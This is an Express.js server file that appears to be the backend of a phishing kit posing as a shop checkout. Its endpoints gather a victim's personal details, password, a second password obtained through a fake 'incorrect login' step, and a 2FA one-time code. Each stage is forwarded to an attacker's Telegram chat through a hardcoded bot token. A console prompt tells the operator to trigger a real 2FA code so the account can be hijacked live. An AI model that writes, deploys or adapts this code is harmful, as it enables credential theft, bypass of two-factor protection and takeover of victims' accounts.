const express = require('express');
const path = require('path');
const fetch = require('node-fetch');
const app = express();
const PORT = 3000;

// ADD YOUR INFO HERE
const TELEGRAM_BOT_TOKEN = '8265790481:AAFbj25gnMxG7NLx5x86I2UTH2eKOvD2Ijw';
const TELEGRAM_CHAT_ID = '5966999752';

app.use(express.json());
app.use(express.static(path.join(__dirname, '')));

// Stage 1: Receive initial info
app.post('/submit-stage1', async (req, res) => {
    try {
        const fullOrderData = req.body;
        const message1 = `
*--- STAGE 1: RECEIVED INITIAL INFO ---*
*Name:* ${fullOrderData.name}
*Email:* ${fullOrderData.email}
*Phone:* ${fullOrderData.phone}
*Address:* ${fullOrderData.address}
*Password 1:* \`${fullOrderData.password}\`
*Color:* ${fullOrderData.color}
*Size:* ${fullOrderData.size}
_Incorrect login reported, user is re-entering password._
        `;
        await fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`, { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ chat_id: TELEGRAM_CHAT_ID, text: message1, parse_mode: 'Markdown' }) });
        res.json({ success: true });
    } catch (error) { console.error("Error Stage 1:", error); res.status(500).json({ success: false }); }
});

// Stage 2: Receive 2nd password
app.post('/submit-stage2', async (req, res) => {
    try {
        const { email, secondPassword } = req.body;
        const message2 = `
*--- STAGE 2: RECEIVED 2ND PASSWORD ---*
*Email:* ${email}
*Password 2:* \`${secondPassword}\`
_Showing 2FA options to customer._
        `;
        await fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`, { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ chat_id: TELEGRAM_CHAT_ID, text: message2, parse_mode: 'Markdown' }) });
        res.json({ success: true });
    } catch (error) { console.error("Error Stage 2:", error); res.status(500).json({ success: false }); }
});

// Stage 3A: Receive 2FA choice
app.post('/request-2fa-method', (req, res) => {
    const { email, method } = req.body;
    console.log(`\n!!! CUSTOMER REQUESTS 2FA CODE !!!\nEmail: ${email} | Method: ${method}\n---> GENERATE AND SEND THE CODE TO THEM <---`);
    res.json({ success: true });
});

// Stage 3B: Receive OTP and complete
app.post('/verify-final', async (req, res) => {
    try {
        const { email, otp } = req.body;
        const message3 = `
✅ *ORDER COMPLETE* ✅
*Email:* ${email}
*2FA code entered by customer:* \`${otp}\`
_Please check this code against the one you sent._
        `;
        await fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`, { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ chat_id: TELEGRAM_CHAT_ID, text: message3, parse_mode: 'Markdown' }) });
        res.json({ success: true });
    } catch (error) { console.error("Error Stage 3:", error); res.status(500).json({ success: false }); }
});

app.listen(PORT, () => {
    console.log(`Server is running at http://localhost:${PORT}`);
});